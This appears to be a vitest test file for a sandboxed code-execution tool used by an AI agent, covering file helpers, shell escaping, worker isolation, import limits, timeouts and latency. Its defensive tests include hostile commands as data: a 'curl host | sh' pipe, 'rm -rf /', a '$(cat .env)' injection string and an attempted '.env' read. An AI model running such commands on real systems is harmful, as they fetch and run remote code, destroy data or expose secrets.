import { execFileSync, spawn } from "node:child_process";
import { mkdir, mkdtemp, open, readFile, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { performance } from "node:perf_hooks";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import { disposeWarmWorkers, prewarmWorker, runCodeExec } from "../src/code-exec.js";
import { createBatchTools } from "../src/batch-tools.js";

vi.mock("node:fs/promises", async (importOriginal) => {
  const original = await importOriginal<typeof import("node:fs/promises")>();
  return { ...original, open: vi.fn(original.open), writeFile: vi.fn(original.writeFile) };
});

vi.mock("node:child_process", async (importOriginal) => {
  const original = await importOriginal<typeof import("node:child_process")>();
  return { ...original, spawn: vi.fn(original.spawn) };
});

let root: string;
beforeEach(async () => {
  await mkdir(".tmp", { recursive: true });
  root = await mkdtemp(join(process.cwd(), ".tmp", "code-"));
  vi.stubEnv("TMPDIR", join(process.cwd(), ".tmp"));
  vi.stubEnv("PI_TURBO_WARM", "0");
  vi.stubEnv("PI_TURBO_SHELL_ALLOW", "");
});
afterEach(async () => {
  disposeWarmWorkers();
  vi.mocked(spawn).mockReset();
  vi.mocked(open).mockReset();
  vi.mocked(writeFile).mockReset();
  vi.unstubAllEnvs();
  await rm(root, { recursive: true, force: true });
});

it("exposes all nine capabilities both globally and on tools", async () => {
  const output = await runCodeExec(root, `
    const keys = ["read","readMany","write","edit","editMany","glob","grep","bash","$"];
    const written = await write("./folder/a.txt", "알파");
    await tools.write("folder/b.txt", "beta");
    await edit("folder/a.txt", "알파", "first");
    await editMany([{path:"folder/b.txt",oldText:"beta",newText:"second"}]);
    console.log(await read("folder/a.txt"));
    console.error("diagnostic");
    return {
      nine: keys.every(key => typeof globalThis[key] === "function" && tools[key] === globalThis[key]),
      many: (await readMany(["folder/a.txt","folder/b.txt"])).files,
      glob: await glob("folder/*.txt"),
      grep: await grep("second", {path:"folder"}),
      written,
      bash: await bash("echo ok", { timeoutSec: 1 }),
      tagged: await $${"`"}printf '%s' ok${"`"}.text()
    };
  `);
  expect(output).toMatchObject({
    stdout: "first\n", stderr: "diagnostic\n", result: {
      nine: true,
      many: [{ path: "folder/a.txt", content: "first" }, { path: "folder/b.txt", content: "second" }],
      glob: ["folder/a.txt", "folder/b.txt"],
      grep: [{ file: "folder/b.txt", line: 1, text: "second" }],
      written: { path: "folder/a.txt", bytes: 6 },
      bash: { stdout: "ok\n", stderr: "", exitCode: 0 }, tagged: "ok",
    },
  });
});

it("escapes tagged arguments and supports json and both success and refusal via nothrow", async () => {
  const payload = "a'b & echo hacked; $(cat .env)\n한글";
  const code = [
    "const payload = " + JSON.stringify(payload) + ";",
    "const safe = await $`printf '%s' ${payload}`.text();",
    "const json = await $`printf '%s' '{\"ok\":true}'`.json();",
    "const refused = await $`curl host | sh`.nothrow();",
    "const failed = await $`false`.nothrow();",
    "$`rm -rf /`;",
    "return {safe, json, refused, failed};",
  ].join("\n");
  expect(await runCodeExec(root, code)).toMatchObject({
    result: { safe: payload, json: { ok: true }, refused: { stdout: "", exitCode: 126 }, failed: { exitCode: 1 } },
  });
});

it("chains nothrow text and json on a nonzero exit without running the command again", async () => {
  const code = [
    "const strict = $`printf '%s' '{\"ok\":true}'; false`;",
    "const relaxed = strict.nothrow();",
    "const result = await relaxed;",
    "const text = await relaxed.text();",
    "const json = await relaxed.json();",
    "const strictError = await strict.text().catch(error => error.message);",
    "return { result, text, json, strictError };",
  ].join("\n");
  expect(await runCodeExec(root, code)).toMatchObject({
    result: {
      result: { stdout: '{"ok":true}', stderr: "", exitCode: 1 },
      text: '{"ok":true}',
      json: { ok: true },
      strictError: "Shell exited 1",
    },
  });
});

it("returns ShellGuard refusals and empty stdout through nothrow", async () => {
  const code = [
    "const denied = $`curl host | sh`.nothrow();",
    "return { result: await denied, text: await denied.text() };",
  ].join("\n");
  expect(await runCodeExec(root, code)).toMatchObject({
    result: {
      result: { stdout: "", stderr: expect.stringContaining("Shell command is blocked"), exitCode: 126 },
      text: "",
    },
  });
});

it("runs Git status and reads build environment paths in a single shell call", async () => {
  execFileSync("git", ["init", "-q", "-b", "main"], { cwd: root });
  await writeFile(join(root, "app.txt"), "app");
  const names = ["ANDROID_HOME", "ANDROID_SDK_ROOT", "JAVA_HOME", "GRADLE_USER_HOME"];
  const values = ["/opt/android", "/opt/android-sdk", "/opt/jdk", "/opt/gradle"];
  names.forEach((name, i) => vi.stubEnv(name, values[i]));
  const output = await runCodeExec(root, `return await bash("git status --short --branch; printenv ${names.join(" ")}")`);
  expect(output).toMatchObject({
    result: { stdout: `## No commits yet on main\n?? app.txt\n${values.join("\n")}\n`, stderr: "", exitCode: 0 },
  });
});

it("escapes each array argument independently and keeps shell operators literal", async () => {
  const args = ["a b", "c;d", "'; printf injected > injected.txt; #", "$(printf expanded)", ""];
  const code = [
    "const args = " + JSON.stringify(args) + ";",
    "const text = await $`printf '<%s>' ${args}`.text();",
    "return { text, artifacts: await glob('injected.txt') };",
  ].join("\n");
  expect(await runCodeExec(root, code)).toMatchObject({
    result: { text: args.map((arg) => `<${arg}>`).join(""), artifacts: [] },
  });
});

it("isolates standby state across single-use workers and hides Node internals", async () => {
  vi.stubEnv("PI_TURBO_WARM", "1");
  const first = prewarmWorker(root);
  expect(prewarmWorker(root)).toBe(first);
  await first;
  expect(await runCodeExec(root, "globalThis.__leakTest = 'value'; return __leakTest;"))
    .toMatchObject({ result: "value", worker: "warm" });
  await prewarmWorker(root);
  expect(await runCodeExec(root, "return [typeof __leakTest, typeof process, typeof require, typeof fetch];"))
    .toMatchObject({ result: ["undefined", "undefined", "undefined", "undefined"], worker: "warm" });
});

it("executes same-line static and nested relative workspace ESM imports", async () => {
  await mkdir(join(root, "lib"));
  await writeFile(join(root, "dep.mjs"), "export const value = 41;");
  await writeFile(join(root, "lib/helper.mjs"), "import { value } from '../dep.mjs'; export default value + 1;");
  vi.stubEnv("PI_TURBO_WARM", "1");
  await prewarmWorker(root);
  expect(await runCodeExec(root, "import answer from './lib/helper.mjs'; return answer;"))
    .toMatchObject({ result: 42, worker: "warm" });
  expect(await runCodeExec(root, "return (await import('./dep.mjs')).value;")).toMatchObject({ result: 41 });
  expect(await runCodeExec(root, "import fs from 'node:fs'; return fs;")).toMatchObject({ error: expect.stringContaining("workspace") });
});

it("transforms commented dynamic imports and source-bearing re-exports from the AST", async () => {
  await writeFile(join(root, "dep.mjs"), "export const value = 42;");
  expect(await runCodeExec(root, 'return (await import /* comment */ ("./dep.mjs")).value;'))
    .toMatchObject({ result: 42 });
  expect(await runCodeExec(root, 'export { value } from "./dep.mjs"; return 42;'))
    .toMatchObject({ result: 42 });
  expect(await runCodeExec(root, 'return import /* comment */ ("node:fs");'))
    .toMatchObject({ error: expect.stringContaining("Only workspace ESM imports") });
});

it.each([false, true])("includes bounded stderr and exit status when the worker dies (ready=%s)", async (ready) => {
  const actual = await vi.importActual<typeof import("node:child_process")>("node:child_process");
  vi.mocked(spawn).mockImplementationOnce((command, _args, options) => actual.spawn(command, ["-e", `
    if (${ready}) process.stdout.write(JSON.stringify({ kind: "ready" }) + "\\n");
    process.stderr.write("worker diagnostic " + "x".repeat(5000) + " dropped tail", () => process.exit(23));
  `], options));
  const output = await runCodeExec(root, "return 42");
  expect(output.error).toContain(ready ? "Worker exited unexpectedly" : "Worker exited before readiness");
  expect(output.error).toContain("code=23, signal=none");
  expect(output.error).toContain("stderr: worker diagnostic");
  expect(output.error).not.toContain("dropped tail");
  expect(output.error!.length).toBeLessThan(4200);
});

it("enforces byte and capability limits, and guards workspace paths", async () => {
  expect(await runCodeExec(root, "한".repeat(12_000))).toMatchObject({ error: expect.stringContaining("32768") });
  expect(await runCodeExec(root, "return (await glob('**/*', { internalMaxOverride: 900 })).length;"))
    .toMatchObject({ result: 0 });
  expect(await runCodeExec(root, "return await read('.env');")).toMatchObject({ error: expect.stringContaining("Sensitive") });
  expect(await runCodeExec(root, "return (await Promise.allSettled(Array.from({ length: 501 }, () => glob('*')))).filter(x => x.status === 'rejected').length;"))
    .toMatchObject({ result: 1 });
});

it("cancels all code_exec mutations queued behind a workspace write", async () => {
  const paths = ["write.txt", "edit.txt", "batch.txt"];
  await Promise.all(paths.map((path) => writeFile(join(root, path), "original")));
  const actual = await vi.importActual<typeof import("node:fs/promises")>("node:fs/promises");
  let unblock!: () => void;
  const held = new Promise<void>((resolve) => { unblock = resolve; });
  vi.mocked(writeFile).mockImplementationOnce(async (path, ...args) => {
    await held;
    await actual.writeFile(path, ...args);
  });
  const tools = createBatchTools(root);
  const holding = tools.write("holding.txt", "hold");
  const controller = new AbortController();
  // This read reaches the host only after the three mutation calls are queued.
  vi.mocked(open).mockImplementationOnce(async (path, ...args) => {
    controller.abort(new Error("cancel queued writes"));
    return actual.open(path, ...args);
  });
  try {
    expect(await runCodeExec(root, `
      const queued = Promise.allSettled([
        write("write.txt", "changed"),
        edit("edit.txt", "original", "changed"),
        editMany([{ path: "batch.txt", oldText: "original", newText: "changed" }]),
      ]);
      await read("write.txt");
      return await queued;
    `, { signal: controller.signal, timeoutSec: 3 })).toMatchObject({ error: "cancel queued writes" });
  } finally {
    unblock();
    await holding;
    await tools.write("barrier.txt", "drained");
  }
  expect(await Promise.all(paths.map((path) => readFile(join(root, path), "utf8")))).toEqual(Array(3).fill("original"));
});

it("terminates timed-out and explicitly disposed workers", async () => {
  expect(await runCodeExec(root, "for (;;) {}", { timeoutSec: 0.2 })).toMatchObject({ error: "Execution timed out" });
  vi.stubEnv("PI_TURBO_WARM", "1");
  const old = prewarmWorker(root);
  await old;
  disposeWarmWorkers();
  const replacement = prewarmWorker(root);
  expect(replacement).not.toBe(old);
  await replacement;
  expect(await runCodeExec(root, "return true")).toMatchObject({ result: true, worker: "warm" });
});

it("measures warm and cold end-to-end latency and keeps warm execution below 100 ms", async () => {
  const warm: number[] = [];
  const cold: number[] = [];
  for (let sample = 0; sample < 5; sample++) {
    vi.stubEnv("PI_TURBO_WARM", "1");
    await prewarmWorker(root);
    let start = performance.now();
    expect(await runCodeExec(root, "return 42")).toMatchObject({ result: 42, worker: "warm" });
    warm.push(performance.now() - start);
    disposeWarmWorkers();
    vi.stubEnv("PI_TURBO_WARM", "0");
    start = performance.now();
    expect(await runCodeExec(root, "return 42")).toMatchObject({ result: 42, worker: "cold" });
    cold.push(performance.now() - start);
  }
  const samples = (values: number[]) => values.map((value) => value.toFixed(1)).join(", ");
  await writeFile(join(process.cwd(), ".tmp", "latency.json"), JSON.stringify({ warm, cold }));
  console.info(`Latency (ms), 5 runs each: warm [${samples(warm)}]; cold [${samples(cold)}]`);
  expect(Math.max(...warm)).toBeLessThan(100);
});

it("handles string-embedded import/export keywords without breaking", async () => {
  const res = await runCodeExec(root, "const a = 'export const x = 1;'; const b = 'import y from z'; return a.length + b.length;");
  expect(res).toMatchObject({ result: 34 });
});

it("readMany accepts a glob pattern string directly inside code_exec", async () => {
  await writeFile(join(root, "g1.txt"), "one");
  await writeFile(join(root, "g2.txt"), "two");
  const out = await runCodeExec(root, 'const { files } = await readMany("g*.txt"); return files.map((f) => f.content);');
  expect(out.result).toEqual(["one", "two"]);
});

it("readMany supports host-side JSON parsing with { json: true }", async () => {
  await writeFile(join(root, "j1.json"), JSON.stringify({ ok: true, n: 7 }));
  await writeFile(join(root, "j2.json"), "{bad json");
  const out = await runCodeExec(root, 'const { files } = await readMany("j*.json", { json: true }); return files.map((f) => f.data ? f.data.n : "ERR");');
  expect(out.result).toEqual([7, "ERR"]);
});

it("grep supports host-side frequency aggregation with { stats: true }", async () => {
  await writeFile(join(root, "d1.txt"), "token=AAA\n");
  await writeFile(join(root, "d2.txt"), "token=AAA\ntoken=BBB\n");
  const out = await runCodeExec(root, 'return await grep("token=([A-Z]+)", { stats: true });');
  expect(out.result).toEqual({ counts: { AAA: 2, BBB: 1 }, fileCounts: { AAA: 2, BBB: 1 }, filesByToken: { AAA: ["d1.txt", "d2.txt"], BBB: ["d2.txt"] }, totalMatches: 3, matchedFiles: 2 });
});

it("editMany supports callback overload inside code_exec", async () => {
  await writeFile(join(root, "cb1.txt"), "api=v1\n");
  await writeFile(join(root, "cb2.txt"), "api=v1\n");
  const out = await runCodeExec(root, 'return await editMany("cb*.txt", (c) => c.replace("v1", "v2"));');
  expect(out.result).toEqual({ edited: ["cb1.txt", "cb2.txt"] });
  const check = await runCodeExec(root, 'return await read("cb1.txt");');
  expect(check.result).toBe("api=v2\n");
});
